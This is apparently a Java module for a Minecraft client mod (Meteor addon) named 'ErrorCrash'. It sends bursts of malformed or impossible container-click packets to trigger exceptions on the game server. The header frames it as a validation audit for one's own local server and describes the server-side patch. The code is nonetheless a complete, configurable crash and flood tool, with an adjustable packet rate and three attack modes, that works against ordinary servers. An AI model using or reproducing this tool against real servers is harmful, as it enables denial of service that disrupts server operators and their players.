package com.example.addon.modules.crash;

import com.example.addon.AddonTemplate;
import it.unimi.dsi.fastutil.ints.Int2ObjectOpenHashMap;
import meteordevelopment.meteorclient.events.game.GameLeftEvent;
import meteordevelopment.meteorclient.events.packets.PacketEvent;
import meteordevelopment.meteorclient.events.world.TickEvent;
import meteordevelopment.meteorclient.settings.BoolSetting;
import meteordevelopment.meteorclient.settings.EnumSetting;
import meteordevelopment.meteorclient.settings.IntSetting;
import meteordevelopment.meteorclient.settings.Setting;
import meteordevelopment.meteorclient.settings.SettingGroup;
import meteordevelopment.meteorclient.systems.modules.Module;
import meteordevelopment.orbit.EventHandler;
import net.minecraft.network.HashedStack;
import net.minecraft.network.protocol.game.ServerboundContainerClickPacket;
import net.minecraft.world.inventory.ContainerInput;

/**
 * AUDIT: Error Crash (malformed click parameters → server exception)
 *
 * Sends ClickSlotC2SPacket with: slot = 2957234 (far OOB), button = 99
 * (not a valid hotbar key or mouse button), and revision = 123344 (stale).
 * A click handler that bounds-checks these parameters only inside business
 * logic (after list access) can throw an ArrayIndexOutOfBoundsException or
 * NullPointerException that either crashes a thread or produces an error
 * stack trace on each packet — N packets/tick = N stack traces/tick.
 *
 * The server must handle every malformed packet gracefully: validate all
 * parameters at the entry point of the handler, never inside business logic,
 * and send a graceful reject/resync instead of propagating an exception.
 *
 * Patch signal: validate slot ∈ [0, handler.size), button ∈ valid set for
 * the given SlotActionType, and revision ≤ current at the very start of the
 * click handler; reject without exception, never let bad input reach world
 * state or inventory mutation code.
 *
 * Requires an open container. Run against your OWN local server only.
 */
public class ErrorCrash extends Module {
    public enum Mode { MALFORMED, IMPOSSIBLE_COMBO, SWAP_OOB }

    private final SettingGroup sgGeneral = settings.getDefaultGroup();

    private final Setting<Mode> mode = sgGeneral.add(new EnumSetting.Builder<Mode>()
        .name("mode")
        .description("MALFORMED = every field garbage (slot 2957234 / button 99 / stale rev). IMPOSSIBLE_COMBO = each field individually valid, but in an impossible combination. SWAP_OOB = a SWAP click with an out-of-range hotbar button (-1) — the former window-crash, targeting the patched Paper 1.20.1 SWAP-handler AIOOBE (regression check).")
        .defaultValue(Mode.MALFORMED).build()
    );
    private final Setting<Integer> amount = sgGeneral.add(new IntSetting.Builder()
        .name("amount").description("Packets per tick.")
        .defaultValue(15).min(1).sliderMax(100).build()
    );

    private final TestCadence cadence = new TestCadence(sgGeneral);
    private final PreStress preStress = new PreStress(sgGeneral);
    private final GracefulResponse gr = new GracefulResponse(sgGeneral);

    private final Setting<Boolean> autoDisable = sgGeneral.add(new BoolSetting.Builder()
        .name("auto-disable").description("Disable when kicked from the server.")
        .defaultValue(true).build()
    );
    private final Setting<Boolean> showStats = sgGeneral.add(new BoolSetting.Builder()
        .name("show-stats").description("Print tick + packet count on deactivate.")
        .defaultValue(true).build()
    );

    private int ticksActive = 0, packetsSent = 0;

    public ErrorCrash() {
        super(AddonTemplate.CRASH_CATEGORY, "error-crash",
            "Sends click-slot packets with garbage fields OR a valid-but-impossible field combination. Tests parameter validation ordering.");
    }

    @Override
    public void onActivate() {
        ticksActive = 0; packetsSent = 0;
        cadence.onActivate(); gr.onActivate(this); preStress.onActivate(this);
    }

    @EventHandler
    private void onTick(TickEvent.Post event) {
        if (mc.player == null || mc.player.containerMenu == null) return;
        ticksActive++;
        gr.tick();
        if (!cadence.shouldFire()) return;
        var handler = mc.player.containerMenu;
        int syncId = handler.containerId;
        for (int i = 0; i < amount.get(); i++) {
            ServerboundContainerClickPacket pkt = switch (mode.get()) {
                // every field garbage
                case MALFORMED -> new ServerboundContainerClickPacket(syncId, 123344, (short) 2957234, (byte) 99,
                    ContainerInput.PICKUP, new Int2ObjectOpenHashMap<>(), HashedStack.EMPTY);
                // valid syncId, valid revision, valid slot 0 — but QUICK_CRAFT with a
                // PICKUP-style button code is an action/button pairing that cannot occur
                case IMPOSSIBLE_COMBO -> new ServerboundContainerClickPacket(syncId, handler.getStateId(), (short) 0, (byte) 99,
                    ContainerInput.QUICK_CRAFT, new Int2ObjectOpenHashMap<>(), HashedStack.EMPTY);
                // SWAP with an out-of-range hotbar button (-1) — folded from window-crash
                case SWAP_OOB -> new ServerboundContainerClickPacket(syncId, handler.getStateId(), (short) 36, (byte) -1,
                    ContainerInput.SWAP, new Int2ObjectOpenHashMap<>(), HashedStack.EMPTY);
            };
            mc.player.connection.send(pkt);
            packetsSent++;
        }
        gr.markFired();
        TestCadence.sendLegit(mc.player, cadence.legitRatio());
    }

    @Override
    public void onDeactivate() {
        if (showStats.get()) {
            info("Summary: %d ticks active, %d packets sent.", ticksActive, packetsSent);
            gr.report(l -> info("%s", l));
        }
        preStress.onDeactivate();
    }

    @EventHandler
    private void onReceivePacket(PacketEvent.Receive event) { gr.onReceive(event.packet); }

    @EventHandler
    private void onGameLeft(GameLeftEvent event) {
        gr.onKick();
        if (autoDisable.get() && isActive()) toggle();
    }
}
